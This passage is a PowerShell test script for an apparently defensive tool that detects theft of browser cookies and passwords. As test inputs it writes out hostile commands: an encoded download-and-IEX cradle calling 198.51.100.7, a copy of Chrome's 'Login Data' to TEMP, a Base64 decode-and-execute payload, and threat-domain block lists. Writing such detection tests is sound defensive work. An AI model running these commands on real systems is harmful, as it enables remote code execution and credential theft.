if (Test-CgAdmin) { Check 'empty path with rights: hides image' (@($blind.Reasons | Where-Object { $_ -like '*скрывает образ*' }).Count -eq 1) }
else { Check 'empty path without rights: not "hides image"' (-not @($blind.Reasons | Where-Object { $_ -like '*скрывает образ*' }).Count) ($blind.Reasons -join '; ') }
$ended = Measure-CgProcessRisk ([PSCustomObject]@{ Id = 2147483000; Name = 'x.exe'; Path = ''; CommandLine = ''; ParentName = 'node.exe'; ParentPath = ''; Ancestors = @(); Risk = 0; Reasons = @() })
Check 'ended process: "path unknown", not "hides image"' ((($ended.Reasons -join ';') -like '*завершился*') -and -not (($ended.Reasons -join ';') -like '*скрывает образ*')) ($ended.Reasons -join '; ')

'--- PowerShell -EncodedCommand is judged by what is inside (4.1.1)'
function Enc([string]$s) { [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($s)) }
function PsRisk([string]$Script, [string]$Pre = '-NoProfile -NonInteractive -ExecutionPolicy Bypass', [string]$Sw = '-EncodedCommand') {
    $p = [PSCustomObject]@{ Id = 2147483000; Name = 'powershell.exe'; Path = ''; CommandLine = "powershell.exe $Pre $Sw $(Enc $Script)"; ParentName = 'node.exe'; ParentPath = ''; Ancestors = @(); Risk = 0; Reasons = @() }
    $p = Measure-CgProcessRisk $p
    [PSCustomObject]@{ Risk = $p.Risk; Level = (Get-CgRiskLevel $p.Risk); Why = ($p.Reasons -join '; ') }
}
# дословно команда из тревоги 05.12.2026: студийный сервер на Node ищет свои процессы
$studio = @'
$ErrorActionPreference = 'SilentlyContinue'
[Console]::OutputEncoding = [System.Text.Encoding]::UTF8
$root = 'C:\GameDev'
$alt = $root.Replace('\', '/')
$items = @(Get-CimInstance Win32_Process | Where-Object {
  ($_.ExecutablePath -and $_.ExecutablePath.StartsWith($root + '\', [StringComparison]::OrdinalIgnoreCase)) -or
  ($_.CommandLine -and (($_.CommandLine.IndexOf($root, [StringComparison]::OrdinalIgnoreCase) -ge 0) -or ($_.CommandLine.IndexOf($alt, [StringComparison]::OrdinalIgnoreCase) -ge 0)))
} | ForEach-Object {
  [pscustomobject]@{ pid = $_.ProcessId; ppid = $_.ParentProcessId; name = $_.Name; exe = $_.ExecutablePath; cmd = $_.CommandLine; created = if ($_.CreationDate) { $_.CreationDate.ToString('o') } else { $null } }
})
ConvertTo-Json -InputObject $items -Compress -Depth 3
'@
Check 'decoded back to the same text' ((Get-CgEncodedCommand "powershell -enc $(Enc 'Get-Date')") -eq 'Get-Date')
Check 'short switch -ec and /e decode too' (((Get-CgEncodedCommand "powershell -ec $(Enc 'Get-Date')") -eq 'Get-Date') -and ((Get-CgEncodedCommand "powershell /e $(Enc 'Get-Date')") -eq 'Get-Date'))
Check '-ExecutionPolicy is not -EncodedCommand' ($null -eq (Get-CgEncodedCommand 'powershell -ex bypass -file a.ps1'))
$r = PsRisk $studio
Check 'studio process list: not an alarm' ($r.Level -in @('OK', 'NOTE')) "$($r.Risk) $($r.Why)"
Check 'studio process list: says it only reads' ($r.Why -like '*только чтение: Get-CimInstance, Where-Object, ForEach-Object, ConvertTo-Json*') $r.Why
$r = PsRisk "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a')"
Check 'encoded download+IEX: CRIT with both reasons' ($r.Level -eq 'CRIT' -and $r.Why -like '*скачивание*' -and $r.Why -like '*IEX*') "$($r.Risk) $($r.Why)"
$r = PsRisk 'Copy-Item "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data" $env:TEMP\x'
Check 'encoded copy of Login Data: CRIT, names the password base' ($r.Level -eq 'CRIT' -and $r.Why -like '*базам паролей*') "$($r.Risk) $($r.Why)"
$r = PsRisk 'Get-Process chrome | % Kill'
Check 'encoded "% Kill" is not read-only' ($r.Why -notlike '*только чтение*' -and $r.Level -eq 'CRIT') "$($r.Risk) $($r.Why)"
$r = PsRisk 'Get-Date > C:\x.txt'
Check 'encoded write to a file is not read-only' ($r.Why -notlike '*только чтение*') $r.Why
$r = PsRisk '& ([scriptblock]::Create("Get-Date"))'
Check 'encoded scriptblock call is not read-only' ($r.Why -notlike '*только чтение*') $r.Why
$r = PsRisk '$c = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String([Console]::In.ReadToEnd())); [Management.Automation.Language.Parser]::ParseInput($c, [ref]$null, [ref]$null)'
Check 'Base64 read and parsed (Claude Code helper): no "another layer"' ($r.Why -notlike '*ещё один слой*') "$($r.Risk) $($r.Why)"
$r = PsRisk 'IEX ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($p)))'
Check 'Base64 decoded and executed: "another layer"' ($r.Why -like '*ещё один слой*' -and $r.Level -eq 'CRIT') "$($r.Risk) $($r.Why)"
$r = PsRisk 'Get-Date' '-nop -w hidden'
Check 'hidden window still counts on its own' ($r.Why -like '*скрытое окно*') $r.Why

'--- audit: key folder rule and transient gaps (3.4)'
$kr = New-CgKeyFolderRule
Check 'key folder rule: files only, not deeper, not the folder' (Test-CgKeyFolderRule $kr)
Check 'key folder rule: same rights as file rules' ($kr.FileSystemRights -eq $script:CgAuditRights)
$oldRule = New-Object System.Security.AccessControl.FileSystemAuditRule((New-Object System.Security.Principal.SecurityIdentifier 'S-1-1-0'), [System.Security.AccessControl.FileSystemRights]'CreateFiles, Delete', [System.Security.AccessControl.InheritanceFlags]'ObjectInherit', [System.Security.AccessControl.PropagationFlags]::None, [System.Security.AccessControl.AuditFlags]::Success)
Check 'old pre-3.4 dir rule is not the key folder rule' (-not (Test-CgKeyFolderRule $oldRule))
$kf = @(Get-CgKeyFolders @([PSCustomObject]@{ Path = 'C:\U\Chrome\User Data\Local State' }, [PSCustomObject]@{ Path = 'C:\U\Chrome\User Data\Default\Network\Cookies' }, [PSCustomObject]@{ Path = 'C:\F\prof\logins.json' }))
Check 'key folders: User Data and Firefox profile only' (($kf -join '|') -eq 'C:\F\prof|C:\U\Chrome\User Data') ($kf -join '|')
$tg = Join-Path $work 'tg'; New-Item -ItemType Directory -Force $tg | Out-Null
$fresh = Join-Path $tg 'Local State'; $old = Join-Path $tg 'Cookies'; $newp = Join-Path $tg 'New'
foreach ($x in $fresh, $old, $newp) { [IO.File]::WriteAllText($x, 'x') }
[IO.File]::SetLastWriteTime($old, (Get-Date).AddHours(-1))
@($fresh, $old) | Set-Content -LiteralPath (Join-Path (Get-CgDir 'state') 'audited-files.txt') -Encoding UTF8
Check 'gap on a file the browser just re-saved: transient' (Test-CgSaclGapTransient @($fresh))
Check 'gap on a file never audited yet: transient' (Test-CgSaclGapTransient @($newp))
Check 'gap on an untouched audited file: real' (-not (Test-CgSaclGapTransient @($old)))
Check 'one real gap among transient ones: real' (-not (Test-CgSaclGapTransient @($fresh, $old)))

'--- own processes changing permissions on the databases (3.4.1)'
. (Join-Path $Root 'lib\Agents.ps1')
$gr = Get-CgRoot
Check 'own script command: guard' (Test-CgOwnScriptCommand ('"{0}" -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "{1}\scripts\Guard-Service.ps1"' -f (Get-CgPsExe), $gr))
Check 'own script command: cleanup, unquoted exe' (Test-CgOwnScriptCommand ('{0} -NoProfile -File "{1}\scripts\Clean-DirAudit.ps1" -Quiet' -f (Get-CgPsExe), $gr))
Check 'own script command: window' (Test-CgOwnScriptCommand ('powershell.exe -STA -File "{0}\CookieGuard.ps1"' -f $gr))
Check 'own script command: launcher exe' (Test-CgOwnScriptCommand ('"{0}\CookieGuard.exe"' -f $gr))
Check 'not own: script elsewhere with the same name' (-not (Test-CgOwnScriptCommand 'powershell.exe -File "C:\Temp\scripts\Guard-Service.ps1"'))
Check 'not own: script in a subfolder of scripts' (-not (Test-CgOwnScriptCommand ('powershell.exe -File "{0}\scripts\x\evil.ps1"' -f $gr)))
$os = New-CgMonitorState
$cf = 'C:\Users\x\AppData\Local\Google\Chrome\User Data\Profile 6\Network\Cookies'
$os.WatchMap[$cf.ToLowerInvariant()] = [PSCustomObject]@{ Path = $cf; Browser = 'Chrome'; IsCanary = $false }
function New-FakeAccess($ProcId, $List, $Mask) {
    $x = '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><EventData>' +
         "<Data Name=`"ObjectName`">$cf</Data><Data Name=`"ProcessName`">$(Get-CgPsExe)</Data>" +
         ('<Data Name="ProcessId">0x{0:x}</Data><Data Name="AccessList">{1}</Data><Data Name="AccessMask">{2}</Data>' -f $ProcId, $List, $Mask) +
         '</EventData></Event>'
    $o = [PSCustomObject]@{ Id = 4663; RecordId = 1; TimeCreated = Get-Date }
    $o | Add-Member ScriptMethod ToXml ([scriptblock]::Create("'" + $x.Replace("'", "''") + "'"))
    return $o
}
$os.OwnPids[25888] = Get-Date
Check 'own pid (exited cleanup): permission change is silent' ($null -eq (Resolve-CgAccessEvent $os (New-FakeAccess 25888 '%%1539' '0x40000')))
Check 'this process: permission change is silent' ($null -eq (Resolve-CgAccessEvent $os (New-FakeAccess $PID '%%1539' '0x40000')))
$rd = Resolve-CgAccessEvent $os (New-FakeAccess 25888 '%%4416' '0x1')
Check 'own pid reading the contents still alerts' ($rd -and $rd.Severity -in @('WARN', 'CRIT')) "$($rd.Severity)"
$os.Seen.Clear()   # тревоги склеиваются по программе и файлу — здесь та же powershell.exe
$st = Resolve-CgAccessEvent $os (New-FakeAccess 31337 '%%1539' '0x40000')
Check 'stranger changing permissions still reported' ($st -and $st.Severity -eq 'WARN') "$($st.Severity) $($st.Title)"
$ld2 = [PSCustomObject]@{ Load = (New-CgLoad) }
Add-CgStage $ld2.Load 'net' 300; Add-CgStage $ld2.Load 'agent:inject' 9000; Add-CgStage $ld2.Load 'net' 100
$lp2 = Pop-CgLoad $ld2
Check 'stages: max per stage, slowest first' ((@($lp2.Stages.Keys)[0] -eq 'agent:inject') -and $lp2.Stages['net'] -eq 300) (($lp2.Stages.GetEnumerator() | ForEach-Object { "$($_.Key)=$($_.Value)" }) -join ' ')

'--- event log read from a bookmark, not by number (3.4.2)'
$sys = @(Get-WinEvent -LogName System -MaxEvents 30 -ErrorAction SilentlyContinue)
if ($sys.Count -ge 30) {
    $from = $sys[-1]
    $want = @($sys[0..28] | ForEach-Object { [int64]$_.RecordId } | Sort-Object)
    $bs = [PSCustomObject]@{ EvBookmark = $from.Bookmark; LastRecordId = [int64]$from.RecordId }
    $sw = [Diagnostics.Stopwatch]::StartNew()
    $got = @((Read-CgSecurityEvents $bs 500 'System' 'EventID>=0') | ForEach-Object { [int64]$_.RecordId })
    $msB = $sw.ElapsedMilliseconds
    Check 'bookmark: the newer events, oldest first' ((($got | Select-Object -First 29) -join ',') -eq ($want -join ',')) "$($got.Count) got, first $($got[0]) want $($want[0])"
    $ns2 = [PSCustomObject]@{ EvBookmark = $null; LastRecordId = [int64]$from.RecordId }
    $sw.Restart()
    $got2 = @((Read-CgSecurityEvents $ns2 500 'System' 'EventID>=0') | ForEach-Object { [int64]$_.RecordId })
    $msN = $sw.ElapsedMilliseconds
    Check 'no bookmark: same events by number' ((($got2 | Select-Object -First 29) -join ',') -eq ($want -join ',')) "$($got2.Count)"
    "  info bookmark $msB ms, by number $msN ms (System log)"
    $cap = Read-CgSecurityEvents $bs 5 'System' 'EventID>=0'   # список одним объектом, как в опросе
    Check 'max respected' ($cap.Count -eq 5) "$($cap.Count)"
    Check 'poll unwraps the list into events' (@($cap)[0].RecordId -gt 0)
} else { '  skip: System log has fewer than 30 events' }

'--- copy sweep walks names, not objects (3.4.2)'
$cs = Join-Path $work 'cs'
foreach ($p in 'a', 'a\b', 'a\b\c', 'a\b\c\d') { New-Item -ItemType Directory -Force (Join-Path $cs $p) | Out-Null }
# глубина 2 — как прежний Get-ChildItem -Depth 2: файлы в a\b да, в a\b\c уже нет
foreach ($p in 'Cookies', 'a\Login Data', 'a\b\cookies.sqlite', 'a\b\c\Login Data', 'a\b\c\d\Cookies', 'a\notes.txt', 'a\b\Old Cookies') { [IO.File]::WriteAllText((Join-Path $cs $p), 'x') }
$oldDb = Join-Path $cs 'a\b\key4.db'; [IO.File]::WriteAllText($oldDb, 'x'); [IO.File]::SetLastWriteTime($oldDb, (Get-Date).AddHours(-1))
$jn = Join-Path $cs 'a\link'; $null = cmd /c mklink /J "$jn" "$(Join-Path $cs 'a\b\c\d')" 2>&1
$acc = New-Object System.Collections.Generic.List[string]
$ns = @{}; foreach ($n in 'cookies', 'login data', 'cookies.sqlite', 'logins.json', 'key4.db') { $ns[$n] = $true }
Find-CgRecentFiles $cs 2 (Get-Date).AddMinutes(-5) $ns $acc
$rel = @($acc | ForEach-Object { $_.Substring($cs.Length + 1) } | Sort-Object)
Check 'sweep: names at depth 0..2 found, deeper and old ones not' (($rel -join '|') -eq 'a\b\cookies.sqlite|a\Login Data|Cookies') ($rel -join '|')
Check 'sweep: junction not followed' (-not @($rel | Where-Object { $_ -like 'a\link*' }).Count)

'--- dangerous sites: lists, safeguards, notifications (3.5)'
. (Join-Path $Root 'lib\AdBlock.ps1')
$txt = "! Title: x`n[Adblock Plus]`n||loadtpastell.org^`n||Bad.Example.COM^`n0.0.0.0 evil.test-site.net`n127.0.0.1 also-bad.org`nplain-bad.io`n||path.only.com/x^`n||opt.com^`$third-party`n1.2.3.4`n||github.io^`n||evil.github.io^`n# comment`n"
$doms = @((Get-CgThreatDomains $txt).ToArray())
Check 'threat lists: adblock, hosts and plain lines parsed' ((@('loadtpastell.org', 'bad.example.com', 'evil.test-site.net', 'also-bad.org', 'plain-bad.io') | Where-Object { $doms -notcontains $_ }).Count -eq 0) ($doms -join ' ')
Check 'threat lists: paths, options and IPs skipped' (-not @($doms | Where-Object { $_ -in @('path.only.com', 'opt.com', '1.2.3.4') }).Count) ($doms -join ' ')
Check 'never block: whole platform' (Test-CgThreatNever 'github.io')
Check 'never block: one subdomain of it is fine' (-not (Test-CgThreatNever 'evil.github.io'))
$tm = New-Object 'System.Collections.Generic.Dictionary[string,string]'
$tm['loadtpastell.org'] = 'popups'; $tm['phish.example'] = 'phishing'
Check 'threat lookup: subdomain matches its listed parent' ((Find-CgThreatHost 'cdn.loadtpastell.org' $tm) -eq 'popups')
Check 'threat lookup: unrelated host' ((Find-CgThreatHost 'loadtpastell.org.example.com' $tm) -eq '')
$prefs = '{"a":{"x":1,"X":2},"profile":{"content_settings":{"exceptions":{"popups":{},"notifications":{"https://mf0.store:443,*":{"last_modified":"13430584423368213","setting":1},"https://ok.example:443,*":{"setting":2}}}}}}'
$sec = Get-CgJsonSection $prefs 'notifications' 'exceptions'
Check 'settings with duplicate keys: notifications section read' ($sec -and $sec.'https://mf0.store:443,*'.setting -eq 1) "$($sec | ConvertTo-Json -Compress)"
$lt = '"{0}" -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "{1}\scripts\Update-Lists.ps1"' -f (Get-CgPsExe), (Get-CgRoot)
Check 'own task: CookieGuard Lists' ((Test-CgOwnTaskCommand 'Задача' '\CookieGuard Lists' $lt) -ne '')
Check 'own process: list update from the scheduler' (Test-CgOwnTaskProcess 'powershell.exe' $lt 'svchost.exe')
Check 'not own: same task name, other script' ((Test-CgOwnTaskCommand 'Задача' '\CookieGuard Lists' ($lt -replace 'Update-Lists', 'Watchdog')) -eq '')

'--- ad list rules: no empty values for Chrome to reject (3.5.1)'
$abLines = @('[Adblock Plus 2.0]', '||ads-one.example^', '||ads-two.example^', '||ads-three.example^', '@@||ok.example^',
             '||x-post.example^$method=post', '||deny.example^$denyallow=a.example|b.example', '||typed.example^$third-party,script',
             '||imp.example^$important', '/banner/*/ad.js$script')
$cv = ConvertFrom-CgFilterLists $abLines
$all = (@($cv.RulesJson) -join "`n")
Check 'compiled: no empty strings in any array' ($all -notmatch '\[""|,""[,\]]') (([regex]::Matches($all, '"[a-zA-Z]+":\[""[^\]]*\]') | Select-Object -First 3 | ForEach-Object Value) -join ' ')
# ConvertFrom-Json в Windows PowerShell отдаёт массив одним объектом — разворачиваем сами
$parsed = @(); foreach ($j in @($cv.RulesJson)) { foreach ($x in ($j | ConvertFrom-Json)) { $parsed += $x } }
Check 'compiled: rules parsed one by one' ($parsed.Count -ge 5) "$($parsed.Count)"
$okM = @('connect', 'delete', 'get', 'head', 'options', 'patch', 'post', 'put', 'other')
$badM = @($parsed | Where-Object { $_.condition.PSObject.Properties['requestMethods'] } | ForEach-Object { $_.condition.requestMethods } | Where-Object { $_ -notin $okM })
Check 'compiled: every request method is one Chrome accepts' (-not $badM.Count) ($badM -join ',')
$bundle = @($parsed | Where-Object { @($_.condition.requestDomains) -contains 'ads-one.example' })
Check 'compiled: plain domains bundled, without methods or exclusions' ($bundle.Count -eq 1 -and -not $bundle[0].condition.PSObject.Properties['requestMethods'] -and -not $bundle[0].condition.PSObject.Properties['excludedRequestDomains']) ($bundle | ConvertTo-Json -Compress -Depth 5)
$mr = @($parsed | Where-Object { $_.condition.PSObject.Properties['requestMethods'] })
Check 'compiled: $method kept where the list asks for it' ($mr.Count -ge 1 -and @($mr[0].condition.requestMethods) -contains 'post')
$dr = @($parsed | Where-Object { $_.condition.PSObject.Properties['excludedRequestDomains'] })
Check 'compiled: $denyallow kept where the list asks for it' ($dr.Count -ge 1 -and @($dr[0].condition.excludedRequestDomains).Count -eq 2)

'--- hiding rules for Yandex: "name.*" sites and smart rules (4.1)'
$cosLines = @('mail.yandex.*##.DirectLine', 'ya.ru,yandex.*##.DirectFeature',
              'mail.yandex.*##div[data-testid="x"] span:has-text(/^Реклама$/):upward(3)',
              'yandex.ru#?#.content__right div[class]:-abp-has(> div > script)',
              '##div:has-text(Реклама)', 'ya.ru##div:xpath(//div)', 'ya.ru##div{color:red}', 'example.com##.ad }body{x')
$cc = ConvertFrom-CgFilterLists $cosLines
$cj = $cc.CssJson | ConvertFrom-Json
Check 'cosmetic: "mail.yandex.*" kept as a site' (@($cj.'mail.yandex.*') -contains '.DirectLine') $cc.CssJson
Check 'cosmetic: "yandex.*" next to a plain domain' ((@($cj.'yandex.*') -contains '.DirectFeature') -and (@($cj.'ya.ru') -contains '.DirectFeature'))
Check 'cosmetic: smart rule for a site kept' (@($cj.'mail.yandex.*') -match ':upward\(3\)').Count
Check 'cosmetic: #?# read as ##' (@($cj.'yandex.ru') -match '-abp-has').Count
Check 'cosmetic: smart rule without a site skipped' ($cc.GenericJson -notmatch 'has-text')
Check 'cosmetic: xpath and braces never pass' ($cc.CssJson -notmatch 'xpath|color:red|\}body')

'--- app cookie store vs copy in Temp (3.5.1)'
Check 'app store: Electron app in Roaming' (Test-CgAppCookieStore 'C:\Users\x\AppData\Roaming\discord\Network\Cookies')
Check 'not app store: standard Temp is not a program' (-not (Test-CgAppCookieStore 'C:\Users\x\AppData\Local\Temp\grab\Default\Network\Cookies'))
Check 'not app store: Windows Temp' (-not (Test-CgAppCookieStore 'C:\Windows\Temp\x\Network\Cookies' -AnyPlace))
Check 'guard sweep: app store outside AppData still recognised' (Test-CgAppCookieStore 'D:\Apps\Foo\Network\Cookies' -AnyPlace)
$cs2 = Join-Path $work 'appstore\AppData\Roaming\Foo\Network'; New-Item -ItemType Directory -Force $cs2 | Out-Null
$cpy = Join-Path $cs2 'Cookies'; [IO.File]::WriteAllText($cpy, 'x'); [IO.File]::SetLastWriteTime($cpy, (Get-Date).AddDays(-3))
Check 'not app store: file with a copy trace (written before created)' (-not (Test-CgAppCookieStore $cpy))

"`nfailures: $fail"
exit $fail
